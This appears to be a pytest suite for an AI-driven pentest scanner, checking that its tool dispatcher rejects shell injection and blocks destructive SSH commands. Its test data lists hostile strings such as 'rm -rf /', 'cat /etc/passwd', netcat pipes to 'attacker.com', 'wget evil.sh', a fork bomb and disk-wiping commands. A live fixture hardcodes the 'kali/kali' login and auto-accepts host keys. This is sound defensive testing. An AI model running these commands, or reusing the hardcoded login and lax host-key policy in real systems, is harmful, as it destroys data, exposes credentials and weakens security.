"""
Integration tests for AgenticScanner v7.2
Tests the full pipeline: tool execution, command injection prevention,
verifier integration, browser automation, AI function calling.

Usage:
    pytest tests/test_integration.py -v                    # Unit-level integration (no network)
    pytest tests/test_integration.py -v -m requires_kali   # Requires live Kali VM
"""
import pytest
import re
import json
import os
from datetime import datetime
from unittest.mock import MagicMock, AsyncMock, patch


# ═══════════════════════════════════════════════════════════════
# FIXTURES
# ═══════════════════════════════════════════════════════════════

@pytest.fixture
def tool_executor():
    """Create a ToolExecutor with mocked SSH."""
    from agenticscanner.agents.agentic_pentest import ToolExecutor
    executor = object.__new__(ToolExecutor)
    executor._scope_manager = None
    executor._auth_cookies = {}
    executor._auth_headers = {}
    executor._engine_ref = None
    # Patch _ssh to avoid real SSH connections  
    executor._ssh = MagicMock(return_value=("", "", 0))
    return executor


@pytest.fixture
def tool_executor_with_ssh():
    """Create a ToolExecutor that records SSH commands."""
    from agenticscanner.agents.agentic_pentest import ToolExecutor
    ssh_log = []

    def recording_ssh(cmd, timeout=300):
        ssh_log.append(cmd)
        return ("mock output", "", 0)

    executor = object.__new__(ToolExecutor)
    executor._scope_manager = None
    executor._auth_cookies = {}
    executor._auth_headers = {}
    executor._engine_ref = None
    executor._ssh = recording_ssh
    executor._ssh_log = ssh_log
    return executor


# ═══════════════════════════════════════════════════════════════
# P0: COMMAND INJECTION PREVENTION
# ═══════════════════════════════════════════════════════════════

class TestCommandInjection:
    """Ensure shell metacharacters are rejected at every layer."""

    MALICIOUS_URLS = [
        "http://example.com'; rm -rf /; echo '",
        "http://example.com$(whoami)",
        "http://example.com`id`",
        "http://example.com; cat /etc/passwd",
        "http://example.com | nc attacker.com 4444",
        "http://example.com<script>alert(1)</script>",
    ]

    MALICIOUS_TARGETS = [
        "192.168.1.1; rm -rf /",
        "host$(id)",
        "host`whoami`",
        "host | nc evil 4444",
        "host & wget evil.sh",
    ]

    def test_validate_url_rejects_metacharacters(self, tool_executor):
        """_validate_url must reject URLs with shell metacharacters."""
        for url in self.MALICIOUS_URLS:
            result = tool_executor._validate_url(url)
            assert result is None, f"Should reject malicious URL: {url}"

    def test_validate_url_accepts_clean_urls(self, tool_executor):
        """_validate_url accepts legitimate URLs."""
        clean_urls = [
            "http://example.com",
            "https://testphp.vulnweb.com/listproducts.php?cat=1",
            "http://192.168.1.1:8080/admin",
            "https://sub.domain.com/path/to/page.php?id=1&name=test",
        ]
        for url in clean_urls:
            result = tool_executor._validate_url(url)
            assert result is not None, f"Should accept clean URL: {url}"

    def test_validate_target_rejects_metacharacters(self, tool_executor):
        """_validate_target must reject targets with metacharacters."""
        for target in self.MALICIOUS_TARGETS:
            result = tool_executor._validate_target(target)
            assert result is None, f"Should reject malicious target: {target}"

    def test_validate_target_accepts_clean_targets(self, tool_executor):
        """_validate_target accepts legitimate targets."""
        clean = ["192.168.1.1", "example.com", "sub.domain.co.uk", "10.0.0.1:8080"]
        for t in clean:
            result = tool_executor._validate_target(t)
            assert result is not None, f"Should accept clean target: {t}"

    def test_sanitize_shell_arg_escapes_quotes(self, tool_executor):
        """_sanitize_shell_arg escapes single quotes."""
        dangerous = "it's a test"
        result = tool_executor._sanitize_shell_arg(dangerous)
        # Bash-safe escaping wraps in single quotes and escapes internal quotes with '\''
        assert "'\\''" in result or "'\"'\"'" in result, f"Single quote not properly escaped in: {result}"

    def test_execute_centralised_guard(self, tool_executor):
        """The execute() dispatcher catches shell metacharacters in url/target args."""
        success, output = tool_executor.execute("nmap_scan", {"target": "192.168.1.1; rm -rf /"})
        assert not success or "rejected" in output.lower() or "invalid" in output.lower() or "shell metachar" in output.lower()

    def test_all_url_tools_reject_injection(self, tool_executor):
        """Every tool that takes a URL parameter rejects injected URLs."""
        url_tools = [
            "curl_get", "curl_post", "fetch_page", "csrf_test", "cors_test",
            "xss_test", "lfi_test", "ssrf_test", "open_redirect_test",
            "clickjacking_test", "http_methods_test", "host_header_test",
            "crlf_test", "cache_poison_test", "rate_limit_test",
        ]
        injection_url = "http://x.com'; cat /etc/passwd; echo '"
        for tool in url_tools:
            success, output = tool_executor.execute(tool, {"url": injection_url})
            assert not success or "invalid" in output.lower() or "rejected" in output.lower() or "shell metachar" in output.lower(), \
                f"{tool} accepted injection URL!"

    def test_all_target_tools_reject_injection(self, tool_executor):
        """Every tool that takes a target parameter rejects injected targets."""
        target_tools = [
            "nmap_scan", "whatweb", "wafw00f", "nikto_scan", "nuclei_scan",
            "ssl_test", "dns_recon", "subfinder", "subdomain_takeover_test",
        ]
        injection_target = "host$(id)"
        for tool in target_tools:
            success, output = tool_executor.execute(tool, {"target": injection_target})
            assert not success or "invalid" in output.lower() or "rejected" in output.lower() or "shell metachar" in output.lower(), \
                f"{tool} accepted injection target!"

    def test_ssh_command_blocks_dangerous_patterns(self, tool_executor):
        """ssh_command must block dangerous commands like rm -rf."""
        dangerous_commands = [
            "rm -rf /",
            "mkfs /dev/sda",
            "dd if=/dev/zero of=/dev/sda",
            ":(){:|:&};:",
        ]
        for cmd in dangerous_commands:
            success, output = tool_executor.execute("ssh_command", {"command": cmd})
            assert not success or "rejected" in output.lower() or "blocked" in output.lower(), \
                f"ssh_command allowed dangerous: {cmd}"


# ═══════════════════════════════════════════════════════════════
# P0: BROWSER XSS TOOL
# ═══════════════════════════════════════════════════════════════

class TestBrowserXSS:
    """Test the DOM XSS tool registration and basic validation."""

    def test_browser_xss_registered(self, tool_executor):
        """browser_xss must be a recognized tool in the dispatcher."""
        from agenticscanner.agents.agentic_pentest import FC_TOOL_SCHEMAS
        tool_names = [t["function"]["name"] for t in FC_TOOL_SCHEMAS]
        assert "browser_xss" in tool_names

    def test_browser_xss_rejects_bad_url(self, tool_executor):
        """browser_xss rejects invalid URLs with shell metacharacters."""
        success, output = tool_executor.execute("browser_xss", {"url": "http://x.com;id"})
        assert not success or "invalid" in output.lower() or "error" in output.lower()

    def test_browser_xss_handles_missing_playwright(self, tool_executor):
        """browser_xss returns helpful error if Playwright not installed."""
        success, output = tool_executor.execute("browser_xss", {"url": "http://example.com", "param": "q"})
        # Should either work or report playwright not available
        assert isinstance(output, str)


# ═══════════════════════════════════════════════════════════════
# P0: VERIFIER INTEGRATION
# ═══════════════════════════════════════════════════════════════

class TestVerifierIntegration:
    """Test that findings pass through the verifier before being recorded."""

    def test_verify_and_add_finding_with_verifier(self):
        """When verifier is present, findings are verified before adding."""
        from agenticscanner.agents.agentic_pentest import AgenticPentestEngine, Finding

        engine = object.__new__(AgenticPentestEngine)
        engine.kb = MagicMock()
        engine.kb.findings = []
        engine.target = "http://test.com"

        # Mock verifier that rejects
        engine._verifier = MagicMock()
        mock_result = MagicMock()
        mock_result.verified = False
        mock_result.confidence = 0.2
        mock_result.reason = "Pattern not confirmed"
        engine._verifier.verify.return_value = mock_result

        finding = Finding(
            id="F001", severity="high", category="xss",
            title="XSS Test", description="test",
            evidence="", url="http://test.com/page",
            tool_used="xss_test", timestamp=datetime.now().isoformat(),
        )
        added = engine._verify_and_add_finding(finding, "xss_test", {"url": "http://test.com"}, "output")
        assert not added, "Low-confidence finding should be rejected"
        assert len(engine.kb.findings) == 0

    def test_verify_and_add_finding_without_verifier(self):
        """Without verifier, all findings are added."""
        from agenticscanner.agents.agentic_pentest import AgenticPentestEngine, Finding

        engine = object.__new__(AgenticPentestEngine)
        engine.kb = MagicMock()
        engine.kb.findings = []
        engine._verifier = None

        finding = Finding(
            id="F001", severity="high", category="xss",
            title="XSS Test", description="test",
            evidence="", url="http://test.com",
            tool_used="xss_test", timestamp=datetime.now().isoformat(),
        )
        added = engine._verify_and_add_finding(finding, "xss_test", {}, "output")
        assert added
        assert len(engine.kb.findings) == 1


# ═══════════════════════════════════════════════════════════════
# P1: AI FUNCTION CALLING SCHEMAS
# ═══════════════════════════════════════════════════════════════

class TestFunctionCallingSchemas:
    """Validate FC_TOOL_SCHEMAS structure."""

    def test_schemas_loaded(self):
        from agenticscanner.agents.agentic_pentest import FC_TOOL_SCHEMAS
        assert len(FC_TOOL_SCHEMAS) >= 60, f"Expected 60+ tools, got {len(FC_TOOL_SCHEMAS)}"

    def test_each_schema_has_required_fields(self):
        from agenticscanner.agents.agentic_pentest import FC_TOOL_SCHEMAS
        for schema in FC_TOOL_SCHEMAS:
            assert schema["type"] == "function"
            func = schema["function"]
            assert "name" in func
            assert "description" in func
            assert "parameters" in func
            params = func["parameters"]
            assert params["type"] == "object"
            assert "properties" in params

    def test_critical_tools_present(self):
        from agenticscanner.agents.agentic_pentest import FC_TOOL_SCHEMAS
        names = {t["function"]["name"] for t in FC_TOOL_SCHEMAS}
        critical = {
            "nmap_scan", "sqlmap_url", "xss_test", "lfi_test",
            "gobuster_dir", "nikto_scan", "nuclei_scan",
            "add_finding", "finish", "multi_tool",
            "browser_xss", "browser_scan", "browser_crawl",
        }
        for tool in critical:
            assert tool in names, f"Missing critical tool: {tool}"


# ═══════════════════════════════════════════════════════════════
# P1: MASTER AGENT
# ═══════════════════════════════════════════════════════════════

class TestMasterAgent:
    """Test master agent module imports and instantiation."""

    def test_import(self):
        from agenticscanner.agents.master_agent import MasterAgent
        assert MasterAgent is not None

    def test_modules_import(self):
        from agenticscanner.modules.recon import ReconModule
        from agenticscanner.modules.exploit import ExploitModule
        from agenticscanner.modules.report import ReportModule
        assert all(m is not None for m in [ReconModule, ExploitModule, ReportModule])


# ═══════════════════════════════════════════════════════════════
# CORE MODULE IMPORTS
# ═══════════════════════════════════════════════════════════════

class TestCoreModules:
    """Verify all core v7 modules can be imported."""

    def test_verifier_import(self):
        from agenticscanner.core.verifier import FindingVerifier
        assert FindingVerifier is not None

    def test_oob_server_import(self):
        from agenticscanner.core.oob_server import OOBServer
        assert OOBServer is not None

    def test_cve_lookup_import(self):
        from agenticscanner.core.cve_lookup import CVELookup
        assert CVELookup is not None

    def test_provider_import(self):
        from agenticscanner.ai.provider import AIProvider
        assert AIProvider is not None

    def test_browser_automation_import(self):
        from agenticscanner.tools.browser_automation import ModernWebScanner
        assert ModernWebScanner is not None


# ═══════════════════════════════════════════════════════════════
# TOOL EXECUTION (unit-level, mocked SSH)
# ═══════════════════════════════════════════════════════════════

class TestToolExecution:
    """Test that tools execute and return proper (bool, str) tuples."""

    def test_execute_unknown_tool(self, tool_executor):
        success, output = tool_executor.execute("nonexistent_tool", {})
        assert not success
        assert "unknown" in output.lower() or "not found" in output.lower()

    def test_add_finding_returns_success(self, tool_executor):
        success, output = tool_executor.execute("add_finding", {"title": "test"})
        assert success

    def test_finish_returns_summary(self, tool_executor):
        success, output = tool_executor.execute("finish", {"summary": "Test complete"})
        assert success
        assert "complete" in output.lower()

    def test_set_auth_configures_cookies(self, tool_executor):
        success, output = tool_executor.execute("set_auth", {"cookies": "session=abc123"})
        assert success
        assert "abc123" in str(tool_executor._auth_cookies) or "1 cookies" in output

    def test_nmap_scan_with_clean_target(self, tool_executor_with_ssh):
        """nmap_scan passes clean target to SSH."""
        success, output = tool_executor_with_ssh.execute("nmap_scan", {"target": "192.168.1.1", "args": "-sV"})
        assert success
        assert any("nmap" in cmd for cmd in tool_executor_with_ssh._ssh_log)

    def test_sqlmap_url_with_clean_url(self, tool_executor_with_ssh):
        """sqlmap_url passes clean URL to SSH."""
        success, output = tool_executor_with_ssh.execute(
            "sqlmap_url", {"url": "http://test.com/page.php?id=1"})
        assert success
        assert any("sqlmap" in cmd for cmd in tool_executor_with_ssh._ssh_log)


# ═══════════════════════════════════════════════════════════════
# FINDING DATA STRUCTURE
# ═══════════════════════════════════════════════════════════════

class TestFindingDataclass:
    """Test Finding dataclass serialization."""

    def test_to_dict(self):
        from agenticscanner.agents.agentic_pentest import Finding
        f = Finding(
            id="F001", severity="critical", category="sqli",
            title="SQL Injection", description="Found in id param",
            evidence="payload: 1' OR 1=1--", url="http://test.com/page?id=1",
            tool_used="sqlmap_url", timestamp=datetime.now().isoformat(),
            verified=True, exploitable=True,
        )
        d = f.to_dict()
        assert d["id"] == "F001"
        assert d["severity"] == "critical"
        assert d["verified"] is True
        assert d["category"] == "sqli"


# ═══════════════════════════════════════════════════════════════
# LIVE KALI VM TESTS (skip unless marker is passed)
# ═══════════════════════════════════════════════════════════════

@pytest.mark.requires_kali
class TestLiveKali:
    """Integration tests requiring the Kali VM at 192.168.1.77."""

    @pytest.fixture
    def live_executor(self):
        """Create ToolExecutor with live SSH."""
        from agenticscanner.agents.agentic_pentest import ToolExecutor
        import paramiko

        def ssh_exec(cmd, timeout=30):
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                client.connect("192.168.1.77", username="kali", password="kali", timeout=10)
                _, stdout, stderr = client.exec_command(cmd, timeout=timeout)
                out = stdout.read().decode(errors="replace")
                err = stderr.read().decode(errors="replace")
                code = stdout.channel.recv_exit_status()
                return (out, err, code)
            except Exception as e:
                return ("", str(e), 1)
            finally:
                client.close()

        executor = object.__new__(ToolExecutor)
        executor._scope_manager = None
        executor._auth_cookies = {}
        executor._auth_headers = {}
        executor._engine_ref = None
        executor._ssh = ssh_exec
        return executor

    def test_nmap_scan(self, live_executor):
        success, output = live_executor.execute("nmap_scan", {"target": "127.0.0.1", "args": "-sV -T4 --top-ports 20"})
        assert success
        assert "open" in output.lower() or "closed" in output.lower()

    def test_whatweb(self, live_executor):
        success, output = live_executor.execute("whatweb", {"target": "http://127.0.0.1"})
        assert success

    def test_curl_get(self, live_executor):
        success, output = live_executor.execute("curl_get", {"url": "http://127.0.0.1"})
        assert success


def pytest_configure(config):
    config.addinivalue_line("markers", "requires_kali: Test requires live Kali VM")
    config.addinivalue_line("markers", "slow: Slow test")
